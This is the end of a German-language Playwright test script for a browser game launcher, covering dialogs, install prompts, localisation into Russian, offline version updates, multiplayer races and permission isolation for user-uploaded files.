      const page = await device({locale: "de-DE"}), app = appOf(page), kept = () => app.locator("body").evaluate(() => ["beutel", "figur", "sitzung"].map(k => localStorage.getItem(`steinrennen-${k}`))), link = where => where.locator("#back:not([hidden])");
      await page.goto(`${url}sternreise/`); await page.evaluate(() => { localStorage.setItem("steinrennen-beutel", '{"coins":12}'); localStorage.setItem("steinrennen-figur", "komet"); localStorage.setItem("steinrennen-sitzung", "{}"); localStorage.setItem("blitzbirne-figur", "frosch"); }); await page.click("#multi-go"); await until(async () => await link(page).textContent() === "Zurück", "Zurück zur Auswahl"); await link(page).click(); await until(async () => await link(page).textContent() === "Alle Spiele", "Weg zu den anderen Spielen"); await wait(400); await link(page).click(); await page.locator("#more").waitFor(); assert.equal(page.url(), url);
      await start(page, "Sternreise"); await app.locator("#solo-go").waitFor(); assert.deepEqual(await kept(), ['{"coins":12}', "komet", null]); assert.equal(await link(app).count(), 0, "Im Launcher führt der Griff dorthin"); await home(page);
      await page.click("#edit"); await page.locator(".app", {hasText: "Sternreise"}).click(); await page.click("#app-delete"); await page.click("#app-delete"); await page.locator("#app-dialog").waitFor({state: "hidden"}); await start(page, "Sternreise"); await app.locator("#solo-go").waitFor(); assert.deepEqual(await kept(), [null, null, null], "Entfernt ist entfernt");
    },
    async "Fenster: Kreuz, Tipp daneben, Zurück-Taste und Wisch nach unten schließen sie, eine Rückfrage braucht eine Antwort"() {
      const windows = {"about-dialog": page => page.click("#about"), "language-dialog": page => page.click("#flag"), "add-dialog": page => page.click("#apps .add"), "app-dialog": page => page.locator(".app", {hasText: "Probe"}).click({button: "right"})}, top = async d => (await d.boundingBox()).y + 14;
      const ways = {Kreuz: (page, d) => d.locator("[data-close]").click(), daneben: page => page.touchscreen.tap(195, 12), Taste: page => page.keyboard.press("Escape"), Wisch: async (page, d) => swipe(page, 150, await top(d), 170)};
      await Promise.all(Object.entries(windows).map(async ([id, show]) => { const page = await device({locale: "de-DE"}); await load(page, doc(`<p>Text</p>`)); await home(page); for (const [way, leave] of Object.entries(ways)) { const d = page.locator(`#${id}[open]`); await show(page); await d.waitFor(); await wait(360); await leave(page, d); await until(async () => !await d.count(), `${id} geht zu: ${way}`); } }));
      const page = await device({locale: "de-DE"}); await page.click("#flag"); const d = page.locator("#language-dialog[open]"); await wait(360); const y = await top(d); await swipe(page, 150, y, 40, 160); await wait(300); assert.equal(await top(d), y, "Ein kurzes Ziehen federt zurück"); assert.equal(await d.evaluate(e => getComputedStyle(e).outlineStyle), "none"); await d.locator("[data-close]").click();
      await load(page, doc(`<p>Text</p><script>window.open("https://seite.example.test/")</script>`)); await page.locator("#ask[open]").waitFor(); await wait(400); await page.touchscreen.tap(195, 12); await swipe(page, 150, (await page.locator("#ask").boundingBox()).y + 14, 170); await wait(400); assert.equal(await page.locator("#ask[open]").count(), 1); await page.click("#ask-no"); await until(async () => !await page.locator("#ask[open]").count(), "Rückfrage beantwortet");
    },
    async "Hinweis zum Installieren: iPhone mit Anleitung, Android mit Knopf, wer schon installiert hat, sieht ihn nicht"() {
      const iphone = value => device({locale: "de-DE"}, `Object.defineProperty(navigator, "standalone", {value: ${value}})`), seen = p => p.locator("#tip").isVisible(), ready = p => p.locator("#more").waitFor();
      const offer = (page, outcome) => page.evaluate(outcome => { const e = new Event("beforeinstallprompt", {cancelable: true}); window.asked = 0; e.prompt = () => { asked++; }; e.userChoice = Promise.resolve({outcome}); dispatchEvent(e); return e.defaultPrevented; }, outcome);
      await Promise.all([(async () => { const p = await iphone(false); await ready(p); assert.ok(await seen(p)); assert.match(await p.textContent("#tip-text"), /Teilen.*Zum Home-Bildschirm/s); assert.equal(await p.locator("#tip-text svg").count(), 1); assert.ok(await p.locator("#tip-go").isHidden()); await shot(p, "tipp-iphone"); await p.click("#tip-no"); assert.equal(await seen(p), false); await p.reload(); await ready(p); assert.equal(await seen(p), false, "Weg bleibt weg"); })(),
        (async () => { const p = await iphone(true); await ready(p); assert.equal(await seen(p), false); })(),
        (async () => {
          const p = await device({locale: "de-DE"}); await ready(p); assert.equal(await seen(p), false, "Erst wenn der Browser es anbietet"); assert.ok(await offer(p, "dismissed")); assert.ok(await seen(p)); await shot(p, "tipp-android"); await p.click("#tip-go"); await until(async () => !await seen(p), "Nach der Antwort weg"); assert.equal(await p.evaluate(() => asked), 1);
          await p.reload(); await ready(p); await offer(p, "accepted"); await p.click("#tip-go"); await until(async () => !await seen(p), "Installiert"); await p.reload(); await ready(p); await offer(p, "accepted"); assert.equal(await seen(p), false); assert.equal(await p.evaluate(() => document.querySelector("link[rel=manifest]").href), `${url}launcher/de.webmanifest`);
        })()]);
    },
    async "Eigene Datei an der Stelle einer Standardapp bekommt deren Rechte nicht"() {
      const page = await device(), app = await start(page, "Sternreise"); await app.locator("#solo-go").waitFor();
      assert.equal(await app.locator("body").evaluate(() => typeof RTCPeerConnection), "function"); await grip(page); assert.match(await page.textContent("#menu-info"), /nur zum Spielen mit anderen/); await page.click("#menu-home");
      await pick(page, "Steinrennen.html", doc(`<p id="o"></p><script>try{new RTCPeerConnection;o.textContent="offen"}catch(e){o.textContent=e.name}</script>`)); await page.locator("#same-dialog[open]").waitFor(); await page.getByText("Bestehende App ersetzen").click(); await app.getByText("NotAllowedError").waitFor(); await page.locator("#ask[open]").waitFor(); assert.match(await page.textContent("#ask-list"), /Andere Geräte/);
    },
    async "App aus mehreren Dateien: Stil, Bild, Skript und Unterseite"() {
      const page = await device(), file = (name, mimeType, text) => ({name, mimeType, buffer: Buffer.from(text)}), app = appOf(page);
      await page.setInputFiles("#file", [file("index.html", "text/html", doc(`<img id="b" src="bild.svg"><p id="o"></p><a href="zwei.html">Weiter</a><script src="app.js"></script>`, `<link rel="stylesheet" href="stil.css"><link rel="icon" href="bild.svg">`)), file("zwei.html", "text/html", doc(`<p>Seite zwei</p><script>document.body.append(localStorage.s)</script>`)),
        file("stil.css", "text/css", "p{color:rgb(1,2,3)}"), file("app.js", "text/javascript", `localStorage.s="gemerkt";o.textContent="Skript läuft"`), file("bild.svg", "image/svg+xml", `<svg xmlns="http://www.w3.org/2000/svg" width="40" height="30"><rect width="40" height="30" fill="red"/></svg>`)]);
      await app.getByText("Skript läuft").waitFor(); assert.deepEqual(await app.locator("#o").evaluate(e => [getComputedStyle(e).color, b.naturalWidth]), ["rgb(1, 2, 3)", 40]); await wait(700); assert.equal(await page.locator("#ask[open]").count(), 0, "keine Frage nach der eigenen Adresse"); await app.getByText("Weiter").click(); await app.getByText("gemerkt").waitFor();
      await home(page); assert.match(await page.locator(".app img").getAttribute("src"), /^data:image\/svg\+xml;base64,/); await until(() => page.locator(".app img").evaluate(i => i.naturalWidth > 0), "Symbol geladen");
    },
    async "Rennen zu zweit geht auch im Launcher, wer eingeladen ist, spielt ohne Launcher mit"() {
      await Promise.all(["Sternreise", "Wortgarten", "Blitzbirne"].map(async game => {
        const {office, host, ben, enter} = await pair(game, "de", "de"); await enter(); await until(async () => /dabei/.test(await ben.app.locator("#lobby-title").textContent()), `${game}: zugelassen`); await shot(ben.page, `lobby-${game}`); await ben.app.locator("#ready").click();
        await host.app.locator("#invite-open").click(); const link = await host.app.locator("#qr").evaluate(() => inviteLink()); assert.match(link, new RegExp(`^${url}${game.toLowerCase()}/#\\d{4}-[\\da-f]{6}${game === "Wortgarten" ? "-de" : ""}$`)); await shot(host.page, `einladen-${game}`);
        if (game === "Blitzbirne") { const page = await device({locale: "de-DE"}); await office.attach(page.context()); await page.goto(link); await page.fill("#name", "Cem"); await page.click("#enter"); await page.locator("#ready").click(); await until(async () => /Cem/.test(await host.app.locator("#guests").textContent()), "Der Eingeladene ist drin"); }
        await host.app.locator("#invite [data-close]").click(); await wait(300);
        await host.app.locator("#start-race").click(); await until(() => ben.app.locator("#board").isVisible(), `${game}: Rennen läuft`); assert.equal(await ben.page.locator("#ask[open]").count(), 0, "Standardapps fragen nicht nach Internet");
      }));
    },
    async "Rennen in zwei Sprachen: Sternreise und Blitzbirne gehen, Wortgarten erklärt, warum nicht"() {
      await Promise.all([...["Sternreise", "Blitzbirne"].map(async game => {
        const {host, ben, enter} = await pair(game, "de", "ru"); await enter(); await until(async () => (await ben.app.locator("#lobby-title").textContent()).trim() && /Ben/.test(await host.app.locator("#lobby").textContent()), "Beide in der Lobby"); assert.doesNotMatch(await ben.app.locator("#lobby").innerText(), GERMAN); await ben.app.locator("#ready").click(); await shot(ben.page, `bereit-ru-${game}`);
        await host.app.locator("#start-race").click(); await until(() => ben.app.locator("#board").isVisible(), "Rennen läuft"); await wait(5500); await shot(ben.page, `rennen-ru-${game}`); assert.doesNotMatch(await ben.app.locator("body").innerText(), GERMAN);
      }), (async () => {
        const {ben} = await pair("Wortgarten", "de", "ru"); await until(async () => /Эта гонка идёт на немецком/.test(await ben.app.locator("body").innerText()), "Hinweis auf die andere Sprache"); await shot(ben.page, "andere-sprache");
      })()]);
    },
    async "Flagge oben rechts: stellt Launcher und Standardapps um, bleibt gemerkt und lädt nichts nach"() {
      const page = await device(), {width} = page.viewportSize(), b = await page.locator("#flag").boundingBox(), from = asked.length; assert.ok(b.x + b.width > width - 25 && b.y < 60 && b.height >= 40, "oben rechts, gut zu treffen");
      assert.equal(await page.getAttribute("#flag", "aria-label"), "Sprache: Deutsch"); for (const game of ["Sternreise", "Wortgarten", "Blitzbirne", "Quatschkopf", "Würfeln", "Rauswurf"]) await add(page, game);
      await page.locator(".app", {hasText: "Sternreise"}).click(); let app = appOf(page); await app.locator("#solo-go").waitFor(); await app.locator("body").evaluate(() => localStorage.setItem("steinrennen-probe", "da")); await wait(300); await home(page);
      const fetched = asked.slice(from); assert.ok(fetched.length > 40); assert.ok(fetched.every(a => a.startsWith("GET ")), "Es wird nur gelesen, nie etwas hochgeladen");
      await page.click("#flag"); await wait(300); await shot(page, "sprache"); assert.deepEqual(await page.locator("#languages button").allTextContents(), ["Deutsch", "Русский"]); await page.locator("#languages button", {hasText: "Русский"}).click(); await page.locator('html[lang="ru"]').waitFor(); await page.locator(".app", {hasText: "Звёздный рейс"}).waitFor();
      assert.equal(await page.title(), "Лаунчер"); assert.equal(await page.getAttribute("#flag", "aria-label"), "Язык: Русский"); await shot(page, "start-ru");
      await page.context().route(u => /wortgarten|sternreise|blitzbirne|quatschkopf|wuerfeln|rauswurf|gemeinsam/.test(u.pathname), r => r.abort()); // Ab hier ohne Netz: Beide Sprachen sind schon da
      await page.locator(".app", {hasText: "Звёздный рейс"}).click(); await app.locator("#solo-go", {hasText: "Один игрок"}).waitFor(); assert.equal(await app.locator("body").evaluate(() => localStorage.getItem("steinrennen-probe")), "da", "Der Spielstand bleibt"); assert.doesNotMatch(await app.locator("body").innerText(), GERMAN); await home(page);
      await page.locator(".app", {hasText: "Сад слов"}).click(); for (const name of ["Дальше", "Поехали!"]) { await app.getByRole("button", {name}).first().click(); await wait(400); } await app.locator("#solo-go", {hasText: "Один игрок"}).waitFor(); assert.doesNotMatch(await app.locator("body").innerText(), GERMAN); await shot(page, "wortgarten-ru"); await home(page);
      await page.locator(".app", {hasText: "Шустрая груша"}).click(); await app.locator("#solo-go", {hasText: "Один игрок"}).waitFor(); await app.locator("#solo-go").click(); await app.locator("#gallery button").nth(37).waitFor(); assert.doesNotMatch(await app.locator("body").innerText(), GERMAN); await shot(page, "blitzbirne-ru"); await home(page);
      await page.locator(".app", {hasText: "Quatschkopf"}).click(); await app.locator("#solo-go", {hasText: "Allein"}).waitFor(); await home(page); // Gibt es nur auf Deutsch
      await page.locator(".app", {hasText: "Würfeln"}).click(); await app.locator("#solo-go", {hasText: "Allein"}).waitFor(); await home(page); await page.locator(".app", {hasText: "Rauswurf"}).click(); await app.locator("#solo-go", {hasText: "Allein"}).waitFor(); await home(page);
      for (const open of ["#about", "#apps .add"]) { await page.click(open); await wait(150); assert.doesNotMatch(unnamed(await page.locator("dialog[open]").innerText()), GERMAN); await page.keyboard.press("Escape"); await wait(100); } assert.doesNotMatch(unnamed(await page.locator("#home").innerText()), GERMAN);
      await page.context().unrouteAll(); await page.click("#flag"); await page.locator("#languages button", {hasText: "Deutsch"}).click(); await page.locator('html[lang="de"]').waitFor(); await page.locator(".app", {hasText: "Sternreise"}).waitFor();
      const russian = await device({locale: "ru-RU"}); assert.equal(await russian.textContent("h1"), "Приложения", "Ein russisches Gerät startet gleich auf Russisch"); assert.doesNotMatch(unnamed(await russian.locator("#home").innerText()), GERMAN); await shot(russian, "leer-ru"); for (const w of [320, 390, 740]) { await russian.setViewportSize({width: w, height: 568}); await add(russian, w === 320 ? "Сад слов" : w === 390 ? "Звёздный рейс" : ""); assert.ok(await russian.evaluate(() => document.documentElement.scrollWidth <= innerWidth && [...document.querySelectorAll(".head>*")].every(e => e.hidden || e.offsetHeight <= 48 && e.scrollWidth <= e.offsetWidth + 1)), `Kopfzeile passt bei ${w}`); await shot(russian, `kopf-ru-${w}`); }
    },
    async "Standardapp aus einer einzelnen Datei wird zur neuen Fassung, Daten und Name bleiben"() {
      const page = await device(); await add(page, "Wortgarten"); await page.locator(".app", {hasText: "Wortgarten"}).click(); const app = appOf(page); await app.getByRole("button", {name: "Weiter"}).first().waitFor(); await app.locator("body").evaluate(() => localStorage.setItem("wortregen-muenzen", "77")); await wait(300); await home(page);
      const entry = work => page.evaluate(work => new Promise(ok => { const r = indexedDB.open("html-viewer"); r.onsuccess = () => { const s = r.result.transaction("files", "readwrite").objectStore("files"), q = s.get("Wortregen.html"); q.onsuccess = () => { const a = q.result; if (work) { a.standard = 20; a.title = "Omas Garten"; a.files = [{name: "Wortregen.html", type: "text/html", buffer: new TextEncoder().encode("<!doctype html><title>Wortgarten</title><p>Alte Fassung").buffer}]; s.put(a, "Wortregen.html"); } s.transaction.oncomplete = () => { r.result.close(); ok([a.standard, a.files.length, a.title]); }; }; }; }), work);
      await entry(true); await page.reload(); await until(async () => (await entry(false))[1] > 20, "Neue Fassung geladen"); assert.equal((await entry(false))[2], "Omas Garten"); await page.locator(".app", {hasText: "Omas Garten"}).click(); await app.getByRole("button", {name: "Weiter"}).first().waitFor(); assert.equal(await app.locator("body").evaluate(() => localStorage.getItem("wortregen-muenzen")), "77");
    },
    async "Neue Fassung: Wer gleich tippt, wartet kurz und bekommt sie, ohne Netz startet die vorhandene"() {
      const page = await device(), app = appOf(page), gates = {}, held = Object.fromEntries(["wortgarten", "sternreise"].map(n => [n, new Promise(open => { gates[n] = open; })])); for (const name of ["Sternreise", "Wortgarten"]) await add(page, name);
      const old = () => page.evaluate(() => new Promise(ok => { const r = indexedDB.open("html-viewer"); r.onsuccess = () => { const s = r.result.transaction("files", "readwrite").objectStore("files"), q = s.getAll(); q.onsuccess = () => { for (const a of q.result) { a.standard = 1; a.files = [{name: a.main, type: "text/html", buffer: new TextEncoder().encode(`<!doctype html><meta http-equiv="Content-Security-Policy" content="script-src 'self'; style-src 'self'"><title>x</title><script src="a.js" data-pakete="b.js"></script><p>Alte Fassung`).buffer}, ...["a.js", "b.js"].map(n => ({name: `${a.main === "Wortregen.html" ? "wortgarten" : "sternreise"}/${n}`, type: "", buffer: new ArrayBuffer(0)}))]; s.put(a, a.name); } s.transaction.oncomplete = () => { r.result.close(); ok(); }; }; }; }));
      const versions = () => page.evaluate(() => new Promise(ok => { const r = indexedDB.open("html-viewer"); r.onsuccess = () => { const q = r.result.transaction("files").objectStore("files").getAll(); q.onsuccess = () => { r.result.close(); ok(Object.fromEntries(q.result.map(a => [a.main, a.standard]))); }; }; }));
      await old(); await page.route(u => /(wortgarten|sternreise)\/index\.html/.test(u.href), async r => { await held[r.request().url().match(/wortgarten|sternreise/)[0]]; await r.continue().catch(() => {}); });
      await page.reload(); await page.locator(".app", {hasText: "Sternreise"}).click(); await page.getByText("„Sternreise“ wird aktualisiert").waitFor(); await shot(page, "neue-fassung"); gates.sternreise(); await app.locator("#solo-go").waitFor(); assert.equal((await versions())["Wortregen.html"], 1, "Sternreise wartet nicht auf Wortgarten"); assert.equal(await page.locator("#toast").textContent().then(t => /aktualisiert/.test(t)), false);
      await home(page); await page.locator(".app", {hasText: "Wortgarten"}).click(); await page.getByText("„Wortgarten“ wird aktualisiert").waitFor(); gates.wortgarten(); await app.getByRole("button", {name: "Weiter"}).first().waitFor(); assert.ok(Object.values(await versions()).every(v => v > 1)); await home(page);
      await old(); await page.route(u => /(wortgarten|sternreise)\//.test(u.href), r => r.abort()); await page.reload(); await page.locator(".app", {hasText: "Sternreise"}).click(); await app.getByText("Alte Fassung").waitFor();
    },
    async "Bleibt der Launcher lange im Speicher, holt er neue Fassungen beim Zurückkommen"() {
      const page = await device(), app = appOf(page), marked = () => page.evaluate(() => window.marke === 1), later = () => page.evaluate(() => { const now = Date.now; Date.now = () => now() + 7e5; }), back = () => page.evaluate(() => { document.dispatchEvent(new Event("visibilitychange")); }); await add(page, "Sternreise"); await page.evaluate(() => { window.marke = 1; });
      await back(); await wait(300); assert.ok(await marked(), "Gleich danach nicht"); await later(); await back(); await wait(500); assert.ok(await marked(), "Dieselbe Fassung: nichts zu tun");
      await page.route(u => u.href === url, async r => { const a = await r.fetch(); r.fulfill({response: a, body: (await a.text()).replace(/version: (\d+)\}/, (_, n) => `version: ${+n + 1}}`)}); }); await page.locator(".app", {hasText: "Sternreise"}).click(); await app.locator("#solo-go").waitFor(); await later(); await back(); await wait(500); assert.ok(await marked(), "Nie mitten im Spiel");
      await grip(page); await page.click("#menu-home"); await until(async () => !await marked().catch(() => true), "neu geladen"); await page.locator(".app", {hasText: "Sternreise"}).waitFor();
    },
    async "Ein bearbeitetes Bildblatt kommt ohne neue Fassung an und ist in der App zu sehen"() {
      const page = await device(), app = appOf(page), other = require("node:fs").readFileSync(require("node:path").join(__dirname, "../sternreise/tiles/extras.png")), shown = () => app.locator('link[data-tiles="steine"]').evaluate(l => l.href.split(",")[1]), kept = () => page.evaluate(() => new Promise(ok => { const r = indexedDB.open("html-viewer"); r.onsuccess = () => { const q = r.result.transaction("files").objectStore("files").getAll(); q.onsuccess = () => { r.result.close(); const reader = new FileReader(); reader.onload = () => ok(reader.result.split(",")[1]); reader.readAsDataURL(new Blob([q.result[0].files.find(f => f.name === "sternreise/tiles/steine.png").buffer])); }; }; }));
      await add(page, "Sternreise"); await page.locator(".app", {hasText: "Sternreise"}).click(); await app.locator("#solo-go").waitFor(); const before = await shown(); assert.equal(before, await kept());
      assert.ok(await app.locator("#solo-go .cut").first().evaluate(async e => { const i = new Image(); i.src = getComputedStyle(e).backgroundImage.slice(5, -2); await i.decode(); return i.naturalWidth === 1792 && !document.documentElement.classList.contains("wait"); }), "Das Bild ist da"); await home(page);
      await page.route(/tiles\/steine\.png/, r => r.fulfill({contentType: "image/png", body: other})); await page.reload(); await until(async () => await kept() === other.toString("base64"), "Neues Blatt gespeichert");
      await page.locator(".app", {hasText: "Sternreise"}).click(); await app.locator("#solo-go").waitFor(); assert.equal(await shown(), other.toString("base64")); await home(page);
      await page.route(/tiles\//, r => r.abort()); await page.reload(); await page.locator(".app", {hasText: "Sternreise"}).click(); await app.locator("#solo-go").waitFor(); assert.equal(await shown(), other.toString("base64"), "Ohne Netz bleibt das gespeicherte");
    },
    async "Kein Name in den Spielen verdeckt etwas, das der Browser selbst so nennt"() { // Safari führt ein Skript sonst gar nicht erst aus
      const page = await device(), own = await page.context().newPage().then(p => p.evaluate(() => Object.getOwnPropertyNames(window))); for (const game of ["wortgarten", "sternreise", "blitzbirne", "quatschkopf", "wuerfeln", "rauswurf"]) {
        await page.goto(`${url}${game}/`); await page.waitForFunction(() => document.querySelector("#solo-go .art").childElementCount); const cdp = await page.context().newCDPSession(page), {names} = await cdp.send("Runtime.globalLexicalScopeNames"); assert.ok(names.length > 100, game);
        const taken = await page.evaluate(own => own.filter(n => { try { return typeof window[n] === "function" && !/\{\s*\[native code\]\s*\}$/.test(Function.prototype.toString.call(window[n])); } catch (e) { return false; } }), own); assert.deepEqual([...names.filter(n => own.includes(n)), ...taken], [], game);
      }
    },
    async "Alte Adressen führen zu den Spielen"() {
      const page = await device(); for (const [old, now] of [["Wortregen.html", "wortgarten/"], ["Steinrennen.html", "sternreise/"]]) { await page.goto(url + old); await until(() => page.url() === url + now, now); }
    },
    async "Aussparungen des Bildschirms bleiben frei und nehmen die Farbe der App an"() {
      const page = await device(), session = await page.context().newCDPSession(page); await session.send("Emulation.setSafeAreaInsetsOverride", {insets: {top: 59, bottom: 34}});
      const app = await load(page, doc(`<script>document.body.append(innerWidth+"x"+innerHeight)</script>`, `<meta name="theme-color" content="#224466">`)); await app.getByText("390x652").waitFor();
      assert.equal(await page.locator("#viewer").evaluate(e => getComputedStyle(e).backgroundColor), "rgb(34, 68, 102)"); await wait(400); await shot(page, "aussparung");
    },
    async "Passt auch dunkel, quer und auf großen Bildschirmen"() {
      await Promise.all([["dunkel", {colorScheme: "dark"}], ["quer", {viewport: {width: 740, height: 340}}], ["gross", {viewport: {width: 1280, height: 800}, hasTouch: false}]].map(async ([name, more]) => {
        const page = await device(more), app = await load(page, doc(`<p>Text</p><script>window.open("https://seite.example.test/")</script>`)); await app.getByText("Text").waitFor(); await page.locator("#ask[open]").waitFor(); await wait(400); await shot(page, `frage-${name}`); await page.click("#ask-no"); await wait(150); await grip(page); await wait(250); await shot(page, `menue-${name}`);
        const [m, v] = [await page.locator("#menu").boundingBox(), page.viewportSize()]; assert.ok(m.x >= 0 && m.y >= 0 && m.x + m.width <= v.width && m.y + m.height <= v.height, `Menü passt ins Bild: ${name}`);
      }));
    },
  };
  let failed = 0; const only = process.argv[3], jobs = Object.entries(parts).filter(([n]) => !only || n.includes(only));
  /* Jeder Teil hat sein eigenes Gerät. Acht gleichzeitig, mehr bremsen sich nur gegenseitig aus */
  await Promise.all(Array.from({length: 8}, async () => { for (let job; (job = jobs.shift());) { const [name, run] = job, t = Date.now(); try { await run(); console.log(`ok  ${name} (${((Date.now() - t) / 1000).toFixed(1)} s)`); } catch (e) { failed++; console.error(`FEHLER  ${name}\n${e.stack.slice(0, 1200)}`); } } }));
  if (problems.length) { failed++; console.error("Fehler auf der Seite:", [...new Set(problems)]); }
  console.log(failed ? `${failed} fehlgeschlagen` : "Alles bestanden"); process.exitCode = failed ? 1 : 0;
  await browser.close(); server.close(); trap.close();
})();
